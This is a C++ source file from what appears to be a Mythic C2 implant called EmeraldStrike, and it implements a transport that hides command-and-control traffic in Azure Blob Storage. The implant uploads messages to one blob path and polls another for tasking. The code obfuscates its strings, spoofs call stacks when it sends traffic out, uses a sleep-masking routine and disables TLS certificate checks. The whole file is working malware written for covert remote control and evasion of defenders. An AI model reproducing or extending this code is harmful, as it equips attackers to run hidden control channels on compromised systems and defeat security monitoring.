// EmeraldStrike v2 — src/transport/azure_blob.cc (P4-F)
//
// Ported from docs/specs-v2/v1-reference/src/transport/azure_blob.cc
// (v1-final). Changes for v2:
//   * every string literal goes through obfstr.h (xstr / XSTR);
//   * DBG/inst conventions match the v2 tree;
//   * the sleepmask-routed do_sleep prototype comes from main.cc's declaration
//     order — declared here locally, matching core/sleep.cc.
//
// Protocol (see the azure_blob C2 profile):
//   PUT  https://{host}/{container}/ats/{message-id}.blob  body = message
//   GET  https://{host}/{container}/sta/{message-id}.blob  poll until 200
//   DELETE the sta blob once consumed
//
// The C2 server relays bytes verbatim between the blobs and Mythic's
// agent_message endpoint, so the wire format here is identical to the HTTP
// profile: base64(uuid36 + payload), response arrives as base64 text.
// No Azure SDK, no management API - plain REST with a container-scoped SAS.
//
// All requests are HTTPS (443) to {account}.blob.core.windows.net. The SAS
// token rides in the query string; nothing is signed client-side.

#include "config.h"
#ifdef AZURE_BLOB_TRANSPORT

#include "common.h"
#include "transport_azure_blob.h"

VOID do_sleep(PINSTANCE inst, DWORD ms);

// LACUNA synthetic-stack dispatch (see transport/http.cc)
#if defined(INCLUDE_EVASION_CALLSTACK_SPOOF) && defined(_WIN64)
#include "evasion/callstack_spoof.h"
#define ES_SPOOFED(inst, fn, n, ...) \
    callstack_spoofed_call((inst), (PVOID)(fn), (n), ##__VA_ARGS__)
#else
#define ghost_chain_plant(inst)      ((void)0)
#define ghost_chain_restore(inst)    ((void)0)
#define ES_SPOOFED(inst, fn, n, ...) ((PVOID)(UINT64)(fn)(__VA_ARGS__))
#endif

// ── WinInet constants (kept local: wininet.h isn't includable) ──
#define HTTP_QUERY_STATUS_CODE       19       // HTTP_QUERY_STATUS_CODE
#define HTTP_QUERY_FLAG_NUMBER       0x20000000
#define INTERNET_SERVICE_HTTP        3
#define INTERNET_FLAG_SECURE         0x00800000
#define INTERNET_FLAG_RELOAD         0x80000000
#define INTERNET_FLAG_NO_CACHE_WRITE 0x04000000
#define INTERNET_OPTION_SECURITY_FLAGS 31
#define SECURITY_FLAG_IGNORE_ALL     0x00003380

// WinHTTP constants (kept local: winhttp.h isn't includable in all toolchains)
#define WINHTTP_QUERY_STATUS_CODE     19
#define WINHTTP_QUERY_FLAG_NUMBER     0x20000000
#define WINHTTP_HEADER_NAME_BY_INDEX  0xFFFFFFFF
#define WINHTTP_FLAG_SECURE           0x00800000
#define WINHTTP_OPTION_SECURITY_FLAGS 31
#define WINHTTP_SEC_FLAG_IGNORE_ALL   0x00003300
#define WINHTTP_ADDREQ_FLAG_ADD       0x20000000

#define BLOB_MAX_POLLS 90              // ~90 * sleep_ms before giving up
#define BLOB_HDR_MAX   512

// ── v4 GUID message-id from a per-instance xorshift (no CRT, no APIs) ──────

static DWORD blob_rand(PINSTANCE inst) {
    UINT64 t = __rdtsc();
    DWORD s = (DWORD)(t >> 16) ^ (DWORD)t ^ inst->Blob.msg_seq ^ (DWORD)(ULONG_PTR)inst;
    if (!s) s = 0x9E3779B9;
    s ^= s << 13; s ^= s >> 17; s ^= s << 5;
    inst->Blob.msg_seq++;
    return s;
}

// Formats an RFC4122 v4 UUID (version nibble 4, variant 10xx) into out[40].
static void blob_msg_id(PINSTANCE inst, char out[40]) {
    BYTE r[16];
    for (int i = 0; i < 16; i += 4) {
        DWORD v = blob_rand(inst);
        r[i]   = (BYTE)(v);
        r[i+1] = (BYTE)(v >> 8);
        r[i+2] = (BYTE)(v >> 16);
        r[i+3] = (BYTE)(v >> 24);
    }
    r[6] = (BYTE)((r[6] & 0x0F) | 0x40);   // version 4
    r[8] = (BYTE)((r[8] & 0x3F) | 0x80);   // variant 10xx

    xstr(_hexd, "0123456789abcdef");
    const char* hex = _hexd;
    int p = 0;
    for (int i = 0; i < 16; i++) {
        if (i == 4 || i == 6 || i == 8 || i == 10) out[p++] = '-';
        out[p++] = hex[r[i] >> 4];
        out[p++] = hex[r[i] & 0x0F];
    }
    out[p] = 0;
}

// append a NUL-terminated string into dst at *pos, capped at cap chars
static void blob_append(char* dst, int* pos, const char* s, int cap) {
    for (; *s && *pos < cap; s++) dst[(*pos)++] = *s;
}

// ── REST request over WinInet or WinHTTP ────────────────────────────────────
//
// Returns the HTTP status code (0 on transport failure). Body (optional) is
// es_malloc'd and returned via resp/resp_len; caller frees.

static DWORD blob_request(PINSTANCE inst, const char* verb, const char* path,
                          const char* extra_hdr, BYTE* body, DWORD body_len,
                          BYTE** resp, DWORD* resp_len) {
    if (resp) *resp = NULL;
    if (resp_len) *resp_len = 0;
    if (!inst->Blob.host[0] || !inst->Blob.container[0]) return 0;

    // Full URL path: /{container}/{path}?{sas}
    char url[1400];
    int up = 0;
    url[up++] = '/';
    blob_append(url, &up, inst->Blob.container, 200);
    if (path[0] != '/') url[up++] = '/';
    blob_append(url, &up, path, 300);
    if (inst->Blob.sas[0]) {
        url[up++] = '?';
        const char* s = inst->Blob.sas;
        if (*s == '?') s++;   // tolerate a leading '?' from the builder
        blob_append(url, &up, s, 1350);
    }
    url[up] = 0;

    xstr(_cts, "Content-Type: application/octet-stream\r\n");
    xstr(_btype, "x-ms-blob-type: BlockBlob\r\n");
    xstr(_ua, "Mozilla/5.0");
    const char* blob_type = (verb[0] == 'P' && verb[1] == 'U') ? _btype : NULL;

#ifdef USE_WININET
    if (!inst->Win32.InternetOpenA || !inst->Win32.HttpSendRequestA ||
        !inst->Win32.HttpQueryInfoA || !inst->Win32.InternetReadFile)
        return 0;

    HINTERNET hSession = inst->Win32.InternetOpenA(_ua, 0, NULL, NULL, 0);
    if (!hSession) return 0;

    HINTERNET hConnect = inst->Win32.InternetConnectA(
        hSession, inst->Blob.host, 443, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
    if (!hConnect) { inst->Win32.InternetCloseHandle(hSession); return 0; }

    DWORD flags = INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_SECURE;
    HINTERNET hReq = inst->Win32.HttpOpenRequestA(hConnect, verb, url, NULL, NULL, NULL, flags, 0);
    if (!hReq) {
        inst->Win32.InternetCloseHandle(hConnect);
        inst->Win32.InternetCloseHandle(hSession);
        return 0;
    }

    DWORD sec = SECURITY_FLAG_IGNORE_ALL;
    inst->Win32.InternetSetOptionA(hReq, INTERNET_OPTION_SECURITY_FLAGS, &sec, sizeof(sec));

    // blob headers: BlockBlob type for PUT, octet-stream content
    char hdr[BLOB_HDR_MAX];
    int hp = 0;
    if (blob_type) blob_append(hdr, &hp, blob_type, BLOB_HDR_MAX - 1);
    if (body) blob_append(hdr, &hp, _cts, BLOB_HDR_MAX - 1);
    if (extra_hdr) blob_append(hdr, &hp, extra_hdr, BLOB_HDR_MAX - 1);
    hdr[hp] = 0;

    // Egress send on the synthetic stack (see transport/http.cc)
    BOOL sent = (BOOL)(UINT_PTR)(UINT64)ES_SPOOFED(
        inst, inst->Win32.HttpSendRequestA, 5,
        hReq, (hdr[0] ? hdr : (const char*)NULL), hp, body, body_len);
    DWORD status = 0;
    if (sent) {
        DWORD sz = sizeof(status);
        inst->Win32.HttpQueryInfoA(hReq,
            HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, &status, &sz, NULL);

        if (resp && status >= 200 && status < 300) {
            DWORD total = 0;
            BYTE* buf = NULL;
            BYTE  tmp[4096];
            DWORD read = 0;
            while (inst->Win32.InternetReadFile(hReq, tmp, sizeof(tmp), &read) && read > 0) {
                BYTE* nb = (BYTE*)es_realloc(inst, buf, total + read);
                if (!nb) { if (buf) es_free(inst, buf); total = 0; break; }
                buf = nb;
                es_memcpy(buf + total, tmp, read);
                total += read;
            }
            if (total > 0) { *resp = buf; if (resp_len) *resp_len = total; }
            else if (buf) es_free(inst, buf);
        }
    }

    inst->Win32.InternetCloseHandle(hReq);
    inst->Win32.InternetCloseHandle(hConnect);
    inst->Win32.InternetCloseHandle(hSession);
    return sent ? status : 0;

#else // USE_WINHTTP

    if (!inst->Win32.WinHttpOpen || !inst->Win32.WinHttpSendRequest ||
        !inst->Win32.WinHttpQueryHeaders || !inst->Win32.WinHttpReadData)
        return 0;

    wchar_t wurl[1400];
    wchar_t whost[256];
    inst->Win32.MultiByteToWideChar(CP_ACP, 0, url, -1, wurl, 1400);
    inst->Win32.MultiByteToWideChar(CP_ACP, 0, inst->Blob.host, -1, whost, 256);

    HINTERNET hSession = inst->Win32.WinHttpOpen(L"Mozilla/5.0", 0, NULL, NULL, 0);
    if (!hSession) return 0;

    HINTERNET hConnect = inst->Win32.WinHttpConnect(hSession, whost, 443, 0);
    if (!hConnect) { inst->Win32.WinHttpCloseHandle(hSession); return 0; }

    wchar_t wverb[8];
    inst->Win32.MultiByteToWideChar(CP_ACP, 0, verb, -1, wverb, 8);

    HINTERNET hReq = inst->Win32.WinHttpOpenRequest(
        hConnect, wverb, wurl, NULL, NULL, NULL, WINHTTP_FLAG_SECURE);
    if (!hReq) {
        inst->Win32.WinHttpCloseHandle(hConnect);
        inst->Win32.WinHttpCloseHandle(hSession);
        return 0;
    }

    inst->Win32.WinHttpSetOption(hReq, WINHTTP_OPTION_SECURITY_FLAGS,
                                 (LPVOID)(DWORD_PTR)WINHTTP_SEC_FLAG_IGNORE_ALL, sizeof(DWORD));

    wchar_t whdr[BLOB_HDR_MAX];
    int hp = 0;
    // xstr is char-only; the WinHTTP header set is short enough to build by
    // hand from the same literals, widened char by char.
    if (blob_type) {
        for (const char* s = _btype; *s && hp < BLOB_HDR_MAX - 1; s++) whdr[hp++] = (wchar_t)*s;
    }
    if (body) {
        for (const char* s = _cts; *s && hp < BLOB_HDR_MAX - 1; s++) whdr[hp++] = (wchar_t)*s;
    }
    if (extra_hdr) {
        for (const char* s = extra_hdr; *s && hp < BLOB_HDR_MAX - 1; s++) whdr[hp++] = (wchar_t)*s;
    }
    whdr[hp] = 0;
    if (hp > 0) {
        inst->Win32.WinHttpAddRequestHeaders(hReq, whdr, (DWORD)-1, WINHTTP_ADDREQ_FLAG_ADD);
    }

    DWORD status = 0;
    // Egress send on the synthetic stack (see transport/http.cc)
    BOOL sent = (BOOL)(UINT_PTR)(UINT64)ES_SPOOFED(
        inst, inst->Win32.WinHttpSendRequest, 7,
        hReq, (LPCWSTR)WINHTTP_HEADER_NAME_BY_INDEX, 0,
        body, body_len, body_len, 0);
    if (sent && inst->Win32.WinHttpReceiveResponse(hReq, NULL)) {
        DWORD sz = sizeof(status);
        inst->Win32.WinHttpQueryHeaders(hReq,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            (LPCWSTR)WINHTTP_HEADER_NAME_BY_INDEX, &status, &sz, NULL);

        if (resp && status >= 200 && status < 300) {
            DWORD total = 0;
            BYTE* buf = NULL;
            DWORD avail = 0;
            while (inst->Win32.WinHttpQueryDataAvailable(hReq, &avail) && avail > 0) {
                BYTE* nb = (BYTE*)es_realloc(inst, buf, total + avail);
                if (!nb) { if (buf) es_free(inst, buf); total = 0; break; }
                buf = nb;
                DWORD read = 0;
                inst->Win32.WinHttpReadData(hReq, buf + total, avail, &read);
                total += read;
            }
            if (total > 0) { *resp = buf; if (resp_len) *resp_len = total; }
            else if (buf) es_free(inst, buf);
        }
    }

    inst->Win32.WinHttpCloseHandle(hReq);
    inst->Win32.WinHttpCloseHandle(hConnect);
    inst->Win32.WinHttpCloseHandle(hSession);
    return sent ? status : 0;

#endif
}

// Retry wrapper: 3 attempts with escalating backoff (0ms, 500ms, 1500ms).
// Returns the HTTP status from the last attempt.
static DWORD blob_request_retry(PINSTANCE inst, const char* verb, const char* path,
                                const char* extra_hdr, BYTE* body, DWORD body_len,
                                BYTE** resp, DWORD* resp_len) {
    static const DWORD backoff_ms[] = { 0, 500, 1500 };
    DWORD status = 0;
    for (int attempt = 0; attempt < 3; attempt++) {
        if (backoff_ms[attempt] > 0)
            inst->Win32.Sleep(backoff_ms[attempt]);
        status = blob_request(inst, verb, path, extra_hdr, body, body_len, resp, resp_len);
        if (status >= 200 && status < 500) return status; // success or client error (no point retrying 4xx)
    }
    return status;
}

static BOOL blob_put(PINSTANCE inst, const char* path, BYTE* data, DWORD len) {
    DWORD st = blob_request_retry(inst, "PUT", path, NULL, data, len, NULL, NULL);
    return st == 201 || st == 200;
}

static BOOL blob_delete(PINSTANCE inst, const char* path) {
    DWORD st = blob_request_retry(inst, "DELETE", path, NULL, NULL, 0, NULL, NULL);
    return st == 202 || st == 200 || st == 404;   // 404 = already gone, fine
}

// ── Send-and-await: the ats/sta polling pattern ─────────────────────────────

BOOL blob_post_response(PINSTANCE inst, BYTE* data, DWORD data_len,
                        BYTE** response, DWORD* resp_len) {
    if (response) *response = NULL;
    if (resp_len) *resp_len = 0;
    if (!data || data_len == 0) return FALSE;

    char msgid[40];
    blob_msg_id(inst, msgid);

    char ats_path[96];
    char sta_path[96];
    {
        xstr(_ats, "ats/");
        xstr(_sta, "sta/");
        xstr(_ext, ".blob");
        int p = 0;
        blob_append(ats_path, &p, _ats, sizeof(ats_path) - 1);
        blob_append(ats_path, &p, msgid, sizeof(ats_path) - 1);
        blob_append(ats_path, &p, _ext, sizeof(ats_path) - 1);
        ats_path[p] = 0;

        p = 0;
        blob_append(sta_path, &p, _sta, sizeof(sta_path) - 1);
        blob_append(sta_path, &p, msgid, sizeof(sta_path) - 1);
        blob_append(sta_path, &p, _ext, sizeof(sta_path) - 1);
        sta_path[p] = 0;
    }

    if (!blob_put(inst, ats_path, data, data_len)) {
        DBG(inst, "[ES] blob: ats PUT failed");
        return FALSE;
    }

    // Poll for the reply. Mythic always answers checkin/get_tasking with a
    // non-empty body, so an empty read is treated as "not ready yet" (same
    // semantics the C2 server's 404 gives). Cap the wait so a wedged container
    // can't hang the main loop forever.
    for (int poll = 0; poll < BLOB_MAX_POLLS; poll++) {
        do_sleep(inst, inst->Config.sleep_ms);

        BYTE* body = NULL;
        DWORD body_len = 0;
        DWORD st = blob_request(inst, "GET", sta_path, NULL, NULL, 0, &body, &body_len);

        if (st == 200 && body && body_len > 0) {
            blob_delete(inst, sta_path);   // consume; best-effort
            if (response) *response = body;
            else es_free(inst, body);
            if (resp_len) *resp_len = body_len;
            return TRUE;
        }
        // st == 404: the reply blob hasn't landed yet (or was relayed and
        // emptied) — treat as "not ready", keep polling. Any other status
        // follows the same path; only a 200 with a non-empty body ends it.
        if (body) es_free(inst, body);
    }

    DBG(inst, "[ES] blob: response poll exhausted");
    return FALSE;
}

#endif // AZURE_BLOB_TRANSPORT
